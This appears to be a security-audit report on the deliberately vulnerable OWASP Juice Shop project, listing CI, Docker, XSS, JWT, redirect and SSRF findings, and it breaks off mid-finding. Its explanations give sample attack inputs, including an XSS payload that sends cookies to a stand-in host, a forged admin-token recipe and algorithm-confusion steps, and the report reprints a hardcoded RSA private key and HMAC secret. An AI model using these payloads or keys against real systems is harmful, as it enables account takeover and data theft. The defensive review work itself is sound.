
## .github/workflows/ci.yml

### [MEDIUM] Unpinned (mutable tag) third-party GitHub Action among SHA-pinned actions
- **File**: `.github/workflows/ci.yml:198`
- **CWE**: CWE-829
- **Evidence**:
```
        - name: "Publish coverage to Coveralls"
          uses: coverallsapp/github-action@v2
          with:
            github-token: ${{ secrets.GITHUB_TOKEN }}
```
- **Explanation**: Every other third-party action in this workflow is pinned to an immutable commit SHA (`actions/checkout@3d3c42e5…`, `nick-fields/retry@ad984534…`, etc.), but `coverallsapp/github-action` is referenced by the floating major-version tag `v2`. A tag can be moved or force-pushed (or the repo compromised/transfer-hijacked), so at any future run GitHub will silently execute attacker-controlled code inside this job — which is granted `secrets.GITHUB_TOKEN`. Because the rest of the pipeline is deliberately SHA-pinned, this is a genuine integrity gap rather than a stylistic inconsistency. Pin the action to a full commit SHA (with a version comment) like all other steps.

### [MEDIUM] Workflow runs without least-privilege `permissions`, exposing a read/write GITHUB_TOKEN to untrusted PR code
- **File**: `.github/workflows/ci.yml:2`
- **CWE**: CWE-269
- **Evidence**:
```
name: "CI/CD Pipeline"
on:
  push:
    branches-ignore:
      - l10n_develop
      - gh-pages
```
- **Explanation**: The file never declares a `permissions:` block (neither at workflow nor job level). The runner therefore issues `GITHUB_TOKEN` with whatever the repository default is — on most repositories that is read/write, i.e. ability to push refs, modify Actions settings, issues, packages, etc. That token is handed to jobs that execute arbitrary code from the pull-request head (`lint`, `e2e-test` which does `npm ci` + `npm start`, `docker-test` which executes the PR's `docker-compose.test.yml`, `custom-config-test`, `smoke-test`) and it is additionally exported into the environment (`GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}`, line 260). A malicious dependency install script or compromised build step in a PR can therefore use the token to write back to the repository instead of being confined to reading. Add a workflow-level `permissions: contents: read` (plus explicitly scoped write permissions only on the `docker`, `heroku` and `coverage-report` jobs).

### [MEDIUM] Production secrets injected into the intentionally vulnerable application process on pull-request builds
- **File**: `.github/workflows/ci.yml:256`
- **CWE**: CWE-522
- **Evidence**:
```
          env:
            SOLUTIONS_WEBHOOK: ${{ secrets.E2E_SOLUTIONS_WEBHOOK }}
            ALCHEMY_API_KEY: ${{ secrets.ALCHEMY_API_KEY }}
            CYPRESS_RECORD_KEY: ${{ secrets.CYPRESS_RECORD_KEY }}
            GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
```
- **Explanation**: The `e2e-test` job is the only test job with **no** `if: github.repository == 'juice-shop/juice-shop'` guard (compare lines 66, 107, 146, 307, 345, 370), so it is triggered by `pull_request` events from any contributor and starts the real Juice Shop server (`start: npm start`) with live secrets in its process environment. Juice Shop is deliberately exploitable — several of its shipped challenges (backup-file disclosure, path traversal / file read, injection endpoints, admin data export) allow reading `process.env` from the running Node process. Anyone who can drive the app (or a malicious PR author who adds a step/log line) obtains `E2E_SOLUTIONS_WEBHOOK`, `ALCHEMY_API_KEY`, `CYPRESS_RECORD_KEY` and the workflow's `GITHUB_TOKEN`, enabling repo tampering, paid API abuse and posting to the internal solutions webhook. Gate this job to the upstream repository (like the other jobs) and/or use scoped, throwaway credentials for CI runs.

### [LOW] Remote install script piped directly into the shell without integrity verification
- **File**: `.github/workflows/ci.yml:352`
- **CWE**: CWE-494
- **Evidence**:
```
        - name: "Install Heroku CLI"
          run: curl https://cli-assets.heroku.com/install.sh | sh
```
- **Explanation**: The workflow downloads and executes an arbitrary script from a third-party host on every deploy run, with no version pin, no checksum and no signature check. If the Heroku asset host or its CDN/DNS is compromised, or if the TLS chain is intercepted in the runner environment, attacker code runs in the `heroku` job — a job that immediately after receives `secrets.HEROKU_API_KEY` (line 365) and deploys to production. Install a pinned, checksum-verified release (or use a SHA-pinned setup action / the official pinned install script with a known hash) instead of `curl | sh`.

### [LOW] Unversioned global npm installation in the release-build job
- **File**: `.github/workflows/ci.yml:277`
- **CWE**: CWE-1104
- **Evidence**:
```
            npm install -g typescript@${{ env.TYPESCRIPT_VERSION }}
            npm install -g @cyclonedx/cyclonedx-npm@$CYCLONEDX_NPM_VERSION
            npm install -g archiver
```
- **Explanation**: `archiver` is installed globally with no version specifier at all (and the other two use open semver ranges `^6.0.3` / `^2.0.0||^3.0.0||^4.0.0`). Each run of `smoke-test` therefore resolves whatever the current "latest" is from the public registry, and the resulting toolchain is used to build the artefact that is subsequently unpacked and started (`package:ci`, lines 284-298) and that feeds the Docker/Heroku release pipeline. A typosquatted or freshly published malicious version of any of these packages (or of a transitive dependency) is executed automatically with no lockfile and no integrity pinning. Pin exact versions or install them as locked devDependencies via `npm ci` so the integrity hashes in `package-lock.json` are enforced.

## Dockerfile

### [MEDIUM] Entire build context baked into the published image (secret / source leakage)
- **File**: `Dockerfile:2`
- **CWE**: CWE-200
- **Evidence**:
```
COPY . /juice-shop
```
- **Explanation**: There is no `.dockerignore` restriction visible, so the whole repository directory is copied into the installer stage (line 2) and then the *entire* installer `/juice-shop` tree is copied into the final, shipped image at line 39 (`COPY --from=installer --chown=65532:0 /juice-shop .`). Any file that happens to live in the build context — `.env` files, TLS private keys, npm tokens/`.npmrc` with registry credentials, CI credentials, `.git` history with previously committed secrets, test fixtures, local config, host-built `node_modules` — ends up permanently in the pushed image, regardless of the fact that it is never used at runtime. Anyone able to pull the image (e.g. from a public registry, which is the case for this project) can extract those artifacts with `docker save`/`docker export` and obtain credentials, tokens or signing keys. Only the explicit runtime paths (`ftp/`, `frontend/dist/`, `logs/`, `data/`, `i18n/`, `build/`, `node_modules/`) should be copied; the rest must be excluded via `.dockerignore`.

### [MEDIUM] Build-time dependencies installed from floating semver ranges (non-reproducible, mutable supply chain)
- **File**: `Dockerfile:6`
- **CWE**: CWE-829
- **Evidence**:
```
RUN npm install -g typescript@^6.0.3
```
- **Explanation**: The globally installed build tools are resolved from ranges rather than exact versions:
```
ARG CYCLONEDX_NPM_VERSION='^2.0.0||^3.0.0||^4.0.0'
RUN npm install -g @cyclonedx/cyclonedx-npm@$CYCLONEDX_NPM_VERSION
```
Because no lockfile, integrity pin, or digest covers these global installs, every rebuild silently fetches whatever the highest matching version (and its transitive dependency tree) currently is in the npm registry. A malicious or compromised release published inside those ranges — including a typosquatted or hijacked package — is pulled automatically into the build environment, where it runs with full access to the source tree, `npm` credentials and network, and its output is baked into the shipped image. Pin exact versions (ideally with `--frozen-lockfile` / integrity hashes) instead of ranges.

### [LOW] Base images referenced by mutable tags instead of digests
- **File**: `Dockerfile:1`
- **CWE**: CWE-829
- **Evidence**:
```
FROM node:24 AS installer
```
- **Explanation**: Both stages (`node:24` on line 1 and `gcr.io/distroless/nodejs24-debian13` on line 23) are addressed by moving major-version tags rather than immutable digests. The tag is re-resolved on every build and can be re-pointed by the registry or by a compromised/typosquatted upstream tag, so the same Dockerfile can produce images containing arbitrary attacker-supplied runtime code with no diff in the Dockerfile and no reproducible artifact. Pinning `@sha256:...` digests (with periodic, verified updates) makes the build reproducible and prevents silent substitution of the build/runtime base.

## ctf.key

### [HIGH] Hard-coded Secret / Cryptographic Key Committed to Source
- **File**: `ctf.key:1`
- **CWE**: CWE-798
- **Evidence**:
```
TRwzkRJnHOTckssAeyJbysWgP!Qc2T
```
- **Explanation**: The file contains a single, high-entropy, non-structural credential (`TRwzkRJnHOTckssAeyJbysWgP!Qc2T` — 30 characters, mixed case, digits and punctuation) stored in plaintext inside the source tree. Anybody with read access to the repository, its history, a CI artifact, or a published container/image obtains the key permanently. An attacker can use it to decrypt/forge whatever the application protects with it (session tokens, signed cookies, API calls, DB/config encryption) — i.e. full authentication bypass or data tampering — and rotation is impossible without a code change and redeploy. Store the value in a secret manager or environment variable / mounted secret, keep it out of VCS (add to `.gitignore`), and rotate the exposed value immediately since it must be considered compromised.

## data/static/securityQuestions.yml

### [MEDIUM] Weak Knowledge-Based Password Recovery (Predictable Security Questions)
- **File**: `data/static/securityQuestions.yml:3`
- **CWE**: CWE-640 (Weak Password Recovery Mechanism for Forgotten Password; see also CWE-1392 / CWE-330 class of guessable factors)
- **Evidence**:
```
# vuln-code-snippet start resetPasswordBjoernOwaspChallenge resetPasswordBjoernChallenge resetPasswordJimChallenge resetPasswordBenderChallenge resetPasswordUvoginChallenge
- # vuln-code-snippet neutral-line resetPasswordJimChallenge
  question: 'Your eldest siblings middle name?' # vuln-code-snippet vuln-line resetPasswordJimChallenge
-
  question: "Mother's maiden name?"
-
  question: "Mother's birth date? (MM/DD/YY)"
-
  question: "Father's birth date? (MM/DD/YY)"
-
  question: "Maternal grandmother's first name?"
-
  question: "Paternal grandmother's first name?"
- # vuln-code-snippet neutral-line resetPasswordBjoernOwaspChallenge
  question: 'Name of your favorite pet?' # vuln-code-snippet vuln-line resetPasswordBjoernOwaspChallenge
-
  question: "Last name of dentist when you were a teenager? (Do not include 'Dr.')"
- # vuln-code-snippet neutral-line resetPasswordBjoernChallenge
  question: 'Your ZIP/postal code when you were a teenager?' # vuln-code-snippet vuln-line resetPasswordBjoernChallenge
- # vuln-code-snippet neutral-line resetPasswordBenderChallenge
  question: 'Company you first work for as an adult?' # vuln-code-snippet vuln-line resetPasswordBenderChallenge
-
  question: 'Your favorite book?'
- # vuln-code-snippet neutral-line resetPasswordUvoginChallenge
  question: 'Your favorite movie?' # vuln-code-snippet vuln-line resetPasswordUvoginChallenge
```
- **Explanation**: The password-reset flow is anchored entirely on a fixed, hardcoded set of shared-knowledge questions that all answer to classic OSINT/social-engineering facts. Every item is either publicly enumerable (LinkedIn/Xing reveal "company you first worked for as an adult", "mother's maiden name", high-school era ZIP code) or trivially brute-forceable because the answer space is tiny and structured (pet names come from a short vocabulary; birth dates are constrained to a plausible few-thousand-value range; "favorite movie/book" overlap heavily across a population). An attacker who knows only a victim's username plus a few minutes of social-media profiling — or who simply iterates a wordlist of pet names / a date range against the reset form — can recover or set a new password and fully take over the account, without ever possessing a factor that only the legitimate user holds. Because the question set is static and globally identical for all users (no per-user secret, no out-of-band token, no randomized challenge), answers harvested once are replayable forever and can be probed against any account. Password reset should rely on a single-use, time-limited, out-of-band secret (e-mail/magic link or OTP) rather than on these questions.

## frontend/src/app/about/about.component.ts

### [HIGH] Stored Cross-Site Scripting via unsanitized feedback comments (DomSanitizer bypass)
- **File**: `frontend/src/app/about/about.component.ts:120`
- **CWE**: CWE-79
- **Evidence**:
```typescript
        .subscribe((feedbacks) => {
          for (let i = 0; i < feedbacks.length; i++) {

            feedbacks[i].comment = `<figcaption><p class="feedback-comment">${
              feedbacks[i].comment
            }</p><div class="feedback-stars">(${this.stars[feedbacks[i].rating]})</div></figcaption>`
            feedbacks[i].comment = this.sanitizer.bypassSecurityTrustHtml(
              feedbacks[i].comment
            )

            this.galleryRef.addImage({
              src: this.images[i % this.images.length],
              args: feedbacks[i].comment
            })
          }
        })
```
- **Explanation**: `feedbackService.find()` returns feedback records that were submitted by arbitrary (unauthenticated, in Juice Shop's case) users. The server-returned `comment` field is string-interpolated directly into an HTML fragment and then explicitly passed to `DomSanitizer.bypassSecurityTrustHtml()`, which tells Angular to skip all sanitization and render the value as trusted markup in the gallery caption (`args` is bound in the gallery template). An attacker who posts feedback containing e.g. `<img src=x onerror="...">`, a `<script>`-equivalent event handler payload, or an `<a>`/`<iframe>` pointing to an attacker domain achieves persistent XSS: the payload executes in every visitor's browser when the About page slideshow renders. Impact includes session/cookie theft (if not `HttpOnly`), CSRF token and Bearer-token exfiltration, performing authenticated actions on behalf of the victim (e.g. basket/order/wallet manipulation, admin actions if an admin views the page), and full page defacement or credential-phishing overlays. The `bypassSecurityTrustHtml` call is the root cause — even with the surrounding `<figcaption>` markup added, the user data must be sanitized (or interpolated via Angular's default escaped binding) instead of being marked trusted.

## frontend/src/app/administration/administration.component.ts

### [HIGH] Stored XSS in admin feedback view via `bypassSecurityTrustHtml`
- **File**: `frontend/src/app/administration/administration.component.ts:92`
- **CWE**: CWE-79
- **Evidence**:
```
        next: (feedbacks) => {
          this.feedbackDataSource = feedbacks
          for (const feedback of this.feedbackDataSource) {
            feedback.comment = this.sanitizer.bypassSecurityTrustHtml(feedback.comment)
          }
```
- **Explanation**: `feedback.comment` is attacker-controlled free text submitted through the public "Customer Feedback" feature. The component explicitly disables Angular's sanitization with `DomSanitizer.bypassSecurityTrustHtml()` and the resulting `SafeHtml` value is rendered in the administration table (`[innerHTML]` binding in `administration.component.html`). An attacker submits feedback such as `<img src=x onerror="fetch('//evil.tld/'+document.cookie)">` or a payload that steals the JWT / calls `/rest/admin/...` endpoints; the payload executes in the browser of every administrator who opens the Administration page. This yields full admin session takeover (token/cookie theft), privileged data exfiltration (all users, emails, feedback), and arbitrary destructive actions such as deleting feedback or invoking the delete-user/credit-card admin functions. No user interaction beyond page load is required.

### [MEDIUM] XSS in admin user table via unsanitized email wrapped in `bypassSecurityTrustHtml`
- **File**: `frontend/src/app/administration/administration.component.ts:74`
- **CWE**: CWE-79
- **Evidence**:
```
          for (const user of this.userDataSource) {
            user.email = this.sanitizer.bypassSecurityTrustHtml(`<span class="${this.doesUserHaveAnActiveSession(user) ? 'confirmation' : 'error'}">${user.email}</span>`)
          }
```
- **Explanation**: The user-supplied `email` value returned by `/rest/users` is interpolated into an HTML string and marked as trusted with `bypassSecurityTrustHtml()`, so no escaping or sanitization is performed. Any account whose stored email/attribute contains HTML metacharacters (e.g. `"><img src=x onerror=...>`, achievable through registration/import flows or any backend path that does not strictly validate the field) executes script in the administration page. Because this page is only reachable by authenticated administrators, this is a targeted privilege-escalation vector: a low-privileged user plants the payload and waits for an admin to view the user list, then steals the admin JWT and performs administrative actions.

## frontend/src/app/app.guard.ts

### [HIGH] JWT claims used for access control are never cryptographically verified
- **File**: `frontend/src/app/app.guard.ts:33`
- **CWE**: CWE-347
- **Evidence**:
```ts
  tokenDecode () {
    let payload: any = null
    const token = localStorage.getItem('token')
    if (token) {
      try {
        payload = jwtDecode(token)
      } catch (err) {
        console.log(err)
      }
    }
    return payload
  }
```
- **Explanation**: `jwtDecode()` from `jwt-decode` only base64-decodes the payload — it performs **no signature verification** and does not check `exp`/`nbf`/`iss`/`aud`. Anyone can hand-craft a token with any claims, e.g. `{"alg":"none","data":{"email":"attacker@attacker.com","role":"admin"}}` (or any self-made RS256/HS256 token with a forged payload), base64-encode it, and store it under the `token` key in `localStorage` (via devtools, or any XSS/injection sink on the page). Every guard in this file then trusts those forged claims and the app unlocks admin/accounting UI surfaces, including the admin navigation, user-management pages and the "deluxe" features. Because the trust decision is made purely on attacker-controlled, unverified data, the client-side authorization is completely bypassable.

### [HIGH] Route authorization enforced only client-side using untrusted token role
- **File**: `frontend/src/app/app.guard.ts:52`
- **CWE**: CWE-863
- **Evidence**:
```ts
  canActivate () {
    const payload = this.loginGuard.tokenDecode()
    if (payload?.data && payload.data.role === roles.admin) {
      return true
    } else {
      this.loginGuard.forbidRoute()
      return false
    }
  }
```
- **Explanation**: `AdminGuard` (and `AccountingGuard` at line 68) authorize protected routes solely from the `role` field of a locally stored, unsigned/unchecked JWT. An unauthenticated attacker simply writes `localStorage.setItem('token', '<forged token with data.role="admin">')` and can then navigate to any guarded route (admin section, user management, accounting/order export screens, loyalty "deluxe" flows via `DeluxeGuard`). The router guard is trivially removable/bypassable in the browser (Angular router API can be invoked from the console), so this must not be the enforcement point — authorization has to be validated server-side on every API call, and the client must treat the role claim as display-only. This results in full exposure of privileged functionality and, if the backend also trusts the same claim, privilege escalation to administrator.

### [LOW] Authentication token accepted without expiration/validity check and stored in localStorage
- **File**: `frontend/src/app/app.guard.ts:17`
- **CWE**: CWE-922
- **Evidence**:
```ts
  canActivate () {
    if (localStorage.getItem('token')) {
      return true
    } else {
      this.forbidRoute('UNAUTHORIZED_ACCESS_ERROR')
      return false
    }
  }
```
- **Explanation**: `LoginGuard` grants access to all "authenticated" routes as soon as *any* non-empty string exists under the `token` key — no signature, expiry (`exp`) or format validation is performed, so a stale, revoked, tampered or completely arbitrary value (e.g. `localStorage.setItem('token','x')`) satisfies the gate and lets an attacker reach authenticated screens. Additionally, keeping the bearer JWT in `localStorage` means it is readable by any script running on the origin, so a single XSS anywhere in the app exfiltrates a token that these same guards then treat as a valid identity. Use an HttpOnly/Secure/SameSite cookie for the session token and validate expiry server-side rather than trusting a local key's presence.

## frontend/src/app/app.routing.ts

## Findings

### [MEDIUM] OAuth bearer token captured from URL fragment and stored in router state
- **File**: `frontend/src/app/app.routing.ts:263`
- **CWE**: CWE-598
- **Evidence**:
```
  {
    matcher: oauthMatcher,
    data: { params: (window.location.href).substr(window.location.href.indexOf('#')) },
    component: OAuthComponent
  },
...
export function oauthMatcher (url: UrlSegment[]): UrlMatchResult {
  if (url.length === 0) {
    return null as unknown as UrlMatchResult
  }
  const path = window.location.href
  if (path.includes('#access_token=')) {
    return ({ consumed: url })
  }

  return null as unknown as UrlMatchResult
}
```
- **Explanation**: The route that handles the OAuth redirect matches on the raw presence of `#access_token=` in `window.location.href` and then copies the *entire* fragment (which, for an implicit-flow response, is `#access_token=<JWT>&state=…`) into the route’s static `data.params`. Consequences:
  * The bearer credential is persisted in the browser URL and therefore in browser/session history, in any proxy/telemetry/log that records the URL, and in anything that reads `location.href` (analytics, third‑party script tags, browser extensions) on that origin.
  * It is also kept alive in the Angular router state and is readable by *every* component that injects `ActivatedRoute`/`Router` (`route.snapshot.data.params`), so the token is broadcast far beyond the code that actually needs it and can be trivially harvested by any XSS or by a component that logs route data.
  * Because `data` is evaluated once at module load, the stale fragment (including the token) stays attached to the route definition for the lifetime of the page.
  An attacker who obtains the URL (shoulder‑surfing, shared link, history file, referrer‑like leaks from the OAuth provider page, log access) can replay the access token and hijack the victim’s session.

### [LOW] Account-security and personal-data routes registered without any access guard
- **File**: `frontend/src/app/app.routing.ts:205`
- **CWE**: CWE-862
- **Evidence**:
```
  {
    path: 'privacy-security',
    component: PrivacySecurityComponent,
    children: [
      {
        path: 'privacy-policy',
        component: PrivacyPolicyComponent
      },
      {
        path: 'change-password',
        component: ChangePasswordComponent
      },
      {
        path: 'two-factor-authentication',
        component: TwoFactorAuthComponent
      },
      {
        path: 'passkeys',
        component: ManagePasskeysComponent,
        canActivate: [LoginGuard]
      },
      {
        path: 'data-export',
        component: DataExportComponent
      },
      {
        path: 'last-login-ip',
        component: LastLoginIpComponent
      }
    ]
  },
```
- **Explanation**: The routing table applies `LoginGuard` to some sensitive routes (`address/*`, `deluxe-membership`, `privacy-security/passkeys`, `administration`, `accounting`) but leaves the security‑critical account operations `change-password`, `two-factor-authentication`, `data-export` and `last-login-ip` (as well as `order-history`, `order-completion/:id`, `wallet`, `saved-payment-methods`, `payment/:entity`) completely unguarded. Since the app uses hash routing (`RouterModule.forRoot(routes, { useHash: true })`), any unauthenticated visitor can directly navigate to `#/privacy-security/change-password`, `#/privacy-security/two-factor-authentication`, `#/privacy-security/data-export`, etc. and the guarded/unguarded component is instantiated with the attacker‑supplied route params already in place. This makes the client‑side “authorization” layer meaningless and inconsistent: it relies entirely on each individual REST call happening to re‑check the session server side, and any endpoint reachable from these components that does not (e.g. a password change / 2FA re‑enrolment / bulk data‑export call) becomes reachable by an unauthenticated attacker. It also gives attackers a stable, unauthenticated surface for credential‑phishing and for probing which backend endpoints actually enforce authentication.

## frontend/src/app/search-result/search-result.component.ts

### [CRITICAL] DOM-based XSS via unsanitized URL query parameter passed to `bypassSecurityTrustHtml`
- **File**: `frontend/src/app/search-result/search-result.component.ts:146`
- **CWE**: CWE-79
- **Evidence**:
```
    filterTable () {
      let queryParam: string = this.route.snapshot.queryParams.q
      if (queryParam) {
        queryParam = queryParam.trim()
        this.ngZone.runOutsideAngular(() => {
          this.io.socket().emit('verifyLocalXssChallenge', queryParam)
        })
        this.dataSource.filter = queryParam.toLowerCase()
        this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam)
```
- **Explanation**: `filterTable()` reads the raw `q` query-string parameter from the route and marks it as trusted HTML with `DomSanitizer.bypassSecurityTrustHtml()`, explicitly disabling Angular's escaping. The resulting `SafeHtml` value is bound in the component template (`searchValue`) and therefore rendered as raw markup. An attacker crafts a URL such as `/search?q=<img src=x onerror="...">` (or a `<svg onload=...>` payload) and lures a victim to it — Angular route query params are not stripped of HTML syntax. Because the payload executes in the origin of the SPA, the attacker can read the JWT stored in `localStorage` (`isLoggedIn()` confirms the token lives there), steal session cookies, perform authenticated actions (basket manipulation, address changes, admin login if an admin visits the link) and deface the page. This is the classic "restful/local XSS" sink: the value never passes through `DomSanitizer.sanitize()` or a whitelist sanitizer such as DOMPurify.

### [HIGH] Stored XSS via server-supplied product description marked as trusted HTML
- **File**: `frontend/src/app/search-result/search-result.component.ts:113`
- **CWE**: CWE-79
- **Evidence**:
```
  trustProductDescription (tableData: any[]) {
    for (let i = 0; i < tableData.length; i++) {
      tableData[i].description = this.sanitizer.bypassSecurityTrustHtml(tableData[i].description)
    }
  }
```
- **Explanation**: Every product returned by `ProductService.search()` has its `description` field wrapped in `bypassSecurityTrustHtml()`, which tells Angular the content is already safe and renders it without escaping. Product descriptions are user-controllable content (they are stored server-side and can be injected through the product-review / restful-API endpoints that Juice Shop exposes, e.g. an authenticated user POSTing a `description` containing `<img src=x onerror=...>`). Once stored, the payload is rendered for every user browsing the search page, turning a single injection into a persistent, self-propagating XSS: session token theft from `localStorage`, forced actions as the victim (order placement, address book writes, password change), and UI spoofing for credential phishing. The description should be sanitized (DOMPurify / `sanitizer.sanitize(SecurityContext.HTML, ...)`) or rendered as plain text instead of being blanket-trusted.

## lib/insecurity.ts

### [CRITICAL] Hardcoded RSA private key used to sign JWTs
- **File**: `lib/insecurity.ts:21`
- **CWE**: CWE-798
- **Evidence**:
```
const privateKey = '-----BEGIN RSA PRIVATE KEY-----\r\nMIICXAIBAAKBgQDNwqLEe9wgTXCbC7+RPdDbBbeqjdbs4kOPOIGzqLpXvJXlxxW8iMz0EaM4BKUqYsIa+ndv3NAn2RxCd5ubVdJJcX43zO6Ko0TFEZx/65gY3BE0O6syCEmUP4qbSd6exou/F+WTISzbQ5FBVPVmhnYhG/kpwt/cIxK5iUn5hm+4tQIDAQABAoGBAI+8xiPoOrA+KMnG/T4jJsG6TsHQcDHvJi7o1IKC/hnIXha0atTX5AUkRRce95qSfvKFweXdJXSQ0JMGJyfuXgU6dI0TcseFRfewXAa/ssxAC+iUVR6KUMh1PE2wXLitfeI6JLvVtrBYswm2I7CtY0q8n5AGimHWVXJPLfGV7m0BAkEA+fqFt2LXbLtyg6wZyxMA/cnmt5Nt3U2dAu77MzFJvibANUNHE4HPLZxjGNXN+a6m0K6TD4kDdh5HfUYLWWRBYQJBANK3carmulBwqzcDBjsJ0YrIONBpCAsXxk8idXb8jL9aNIg15Wumm2enqqObahDHB5jnGOLmbasizvSVqypfM9UCQCQl8xIqy+YgURXzXCN+kwUgHinrutZms87Jyi+D8Br8NY0+Nlf+zHvXAomD2W5CsEK7C+8SLBr3k/TsnRWHJuECQHFE9RA2OP8WoaLPuGCyFXaxzICThSRZYluVnWkZtxsBhW2W8z1b8PvWUE7kMy7TnkzeJS2LSnaNHoyxi7IaPQUCQCwWU4U+v4lD7uYBw00Ga/xt+7+UqFPlPVdz1yyr4q24Zxaw0LgmuEvgU5dycq8N7JxjTubX0MIRR+G9fmDBBl8=\r\n-----END RSA PRIVATE KEY-----'
```
- **Explanation**: The full RSA private key that signs all application JWTs (`authorize()`, line 54) is committed in the source tree, and the matching public key lives in a publicly served path (`encryptionkeys/jwt.pub`, read on line 20). Anyone with read access to the repository/image can mint arbitrarily forged tokens, e.g. `jwt.sign({ data: { id: 1, email: 'admin@juice-sh.op', role: 'admin' } }, privateKey, { algorithm: 'RS256' })`, and bypass every authorization check built on `verify()`/`decode()` (`isAccounting`, `isDeluxe`, `isCustomer`). The same key is also reused as the HMAC key in `deluxeToken()` (line 150), so the "deluxe" membership proof is forgeable too. This is complete authentication and authorization compromise.

### [HIGH] Open redirect due to substring match against allow-list
- **File**: `lib/insecurity.ts:136`
- **CWE**: CWE-601
- **Evidence**:
```
export const isRedirectAllowed = (url: string) => {
  let allowed = false
  for (const allowedUrl of redirectAllowlist) {
    allowed = allowed || url.includes(allowedUrl) // vuln-code-snippet vuln-line redirectChallenge
  }
  return allowed
}
```
- **Explanation**: The allow-list test uses `String.includes()` instead of parsing the URL and comparing the origin/host. Any URL that merely *contains* an allowed URL as a substring passes, so an attacker can register e.g. `https://evil.tld/?next=https://github.com/juice-shop/juice-shop`, `https://github.com@evil.tld/`, or `https://evil.tld/#http://leanpub.com/juice-shop` and the redirect guard returns `true`. The application then issues a redirect to the attacker-controlled host, enabling phishing that inherits the trusted domain's context and theft of tokens/credentials passed in the redirect target.

### [HIGH] Hardcoded HMAC secret in source code
- **File**: `lib/insecurity.ts:42`
- **CWE**: CWE-798
- **Evidence**:
```
export const hmac = (data: string) => crypto.createHmac('sha256', 'pa4qacea4VK9t9nGv7yZtwmj').update(data).digest('hex')
```
- **Explanation**: The key material for the application's HMAC is a static literal in the source. Anyone who can read the code (source disclosure, published container, leaked image layer) can recompute every value derived from `hmac()` — e.g. signed checksums/proofs used for integrity decisions and the `b2c`/order-hash style values in Juice Shop — allowing an attacker to forge valid values for arbitrary inputs and defeat whatever integrity check those MACs implement. Because the secret is compile-time fixed, it also cannot be rotated without a code change.

### [MEDIUM] Session token cookie set without HttpOnly, Secure or SameSite attributes
- **File**: `lib/insecurity.ts:192`
- **CWE**: CWE-1004
- **Evidence**:
```
      jwt.verify(token, publicKey, (err: Error | null, decoded: any) => {
        if (err === null && decoded?.data !== undefined) {
          authenticatedUsers.put(token, decoded)
          res.cookie('token', token)
        }
      })
```
- **Explanation**: The bearer JWT that authenticates the user (`authenticatedUsers.tokenMap`, consulted by `from()`/`appendUserId()`) is written to a cookie with no options object, so it defaults to `HttpOnly=false`, `Secure=false`, `SameSite=Lax`/unset. Any XSS or any injected script (and every network observer on plain HTTP) can read `document.cookie` and exfiltrate a long-lived, fully privileged session token; the same cookie is also sent on cross-site requests, enabling CSRF against state-changing endpoints. Because the token is a self-contained RS256 JWT with no server-side revocation, the stolen session stays valid until its `exp`.

### [MEDIUM] JWT verification accepts attacker-chosen algorithms (RS256→HS256 confusion)
- **File**: `lib/insecurity.ts:52`
- **CWE**: CWE-327
- **Evidence**:
```
export const isAuthorized = () => expressJwt(({ secret: publicKey }) as any)
```
- **Explanation**: `express-jwt` is configured with only a `secret` and no `algorithms`/` algorithms: ['RS256'] ` restriction, so the underlying `jsonwebtoken.verify()` honours whatever `alg` is present in the token header. The verifying key is an RSA *public* key, which is not secret — an attacker can take the public PEM from `encryptionkeys/jwt.pub`, set `{"alg":"HS256"}` in the header and HMAC-sign his own payload (e.g. `{"data":{"role":"admin"}}`) using that PEM as the secret. If the library accepts the PEM string as an HMAC key, the signature validates and the attacker is authenticated as an arbitrary user/admin, bypassing route-level authorization. The same pattern (`jws.verify` on line 55) also performs no algorithm pinning.

### [MEDIUM] Unsigned, fully predictable coupon codes allow discount forgery
- **File**: `lib/insecurity.ts:97`
- **CWE**: CWE-347
- **Evidence**:
```
export const generateCoupon = (discount: number, date = new Date()) => {
  const coupon = utils.toMMMYY(date) + '-' + discount
  return z85.encode(coupon)
}

export const discountFromCoupon = (coupon?: string) => {
  if (!coupon) {
    return undefined
  }
  const decoded = z85.decode(coupon)
  if (decoded && (hasValidFormat(decoded.toString()) != null)) {
    const parts = decoded.toString().split('-')
    const validity = parts[0]
    if (utils.toMMMYY(new Date()) === validity) {
      const discount = parts[1]
      return parseInt(discount)
```
- **Explanation**: A coupon is nothing more than `z85(MMMYY + '-' + discount)` — there is no MAC or signature, and the "validity" component is just the current month/year which is publicly computable. Anyone can therefore mint a coupon for any amount (`z85('MAY26-99')`) and submit it, and the server will trust the embedded discount and apply it to the order. This is a business-logic/integrity break: unbounded, attacker-chosen price reductions.

### [MEDIUM] Weak MD5 used as the application hash primitive
- **File**: `lib/insecurity.ts:41`
- **CWE**: CWE-328
- **Evidence**:
```
export const hash = (data: string) => crypto.createHash('md5').update(data).digest('hex')
```
- **Explanation**: All values produced by `hash()` are unprotected MD5 digests. MD5 is collision-broken and, when used over low-entropy inputs (emails, user IDs, short codes), is trivially brute-forced with rainbow/GPU tables. An attacker who can observe hash outputs can recover the pre-images or craft a second input with the identical digest, defeating any integrity or uniqueness assumption placed on this primitive.

### [MEDIUM] Bypassable regex-based HTML sanitiser
- **File**: `lib/insecurity.ts:59`
- **CWE**: CWE-184
- **Evidence**:
```
export const sanitizeLegacy = (input = '') => input.replace(/<(?:\w+)\W+?[\w]/gi, '')
```
- **Explanation**: `sanitizeLegacy` is a deny-list "filter" that strips only a tag when it is immediately followed by `<word` + non-word char + word char. It does not parse HTML, does not handle encoding, and is trivially bypassed — e.g. `<img src=1 onerror=alert(1)>` survives (the regex consumes only `<img s`, and the leftover payload is still a valid tag for the browser), as do `<svg/onload=...>`, `<svg<<script>alert(1)</script>` mutation-XSS tricks and entity/attribute-context payloads. Any sink that relies on this function for stored/reflected XSS protection remains injectable.

## lib/utils.ts

## Findings

### [HIGH] Server-Side Request Forgery in outbound HTTP download helper (`download` / `downloadToFile`)
- **File**: `lib/utils.ts:115`
- **CWE**: CWE-918
- **Evidence**:
```ts
const download = async (url: string, options: DownloadOptions, redirectsLeft = 10): Promise<Buffer> => {
  return await new Promise((resolve, reject) => {
    const client = url.startsWith('https:') ? https : http
    client.get(url, { agent: options.agent }, (res) => {
      const status = res.statusCode ?? 0
      if (status >= 300 && status < 400 && res.headers.location) {
        res.resume()
        if (redirectsLeft > 0) {
          download(new URL(res.headers.location, url).toString(), options, redirectsLeft - 1).then(resolve, reject)
        } else {
          reject(new Error('Too many redirects'))
        }
      } else if (status < 200 || status >= 300) {
```
